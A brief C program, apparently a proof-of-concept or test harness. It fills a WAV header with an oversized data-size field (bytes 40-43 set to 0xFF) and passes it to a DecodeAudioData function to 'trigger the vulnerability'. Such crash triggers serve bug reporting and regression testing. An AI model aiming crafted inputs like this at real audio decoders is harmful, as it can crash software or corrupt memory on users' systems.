#include <stdio.h>
#include <stdlib.h>
#include <string.h>

void DecodeAudioData(const char *wavData, size_t wavSize);

int main() {
    // Create a crafted WAV file with an invalid header
    char wavData[50] = {0};
    wavData[40] = 0xFF; // Set audio data size to an invalid large value
    wavData[41] = 0xFF;
    wavData[42] = 0xFF;
    wavData[43] = 0xFF;

    // This should trigger the vulnerability
    DecodeAudioData(wavData, sizeof(wavData));
    return 0;
}
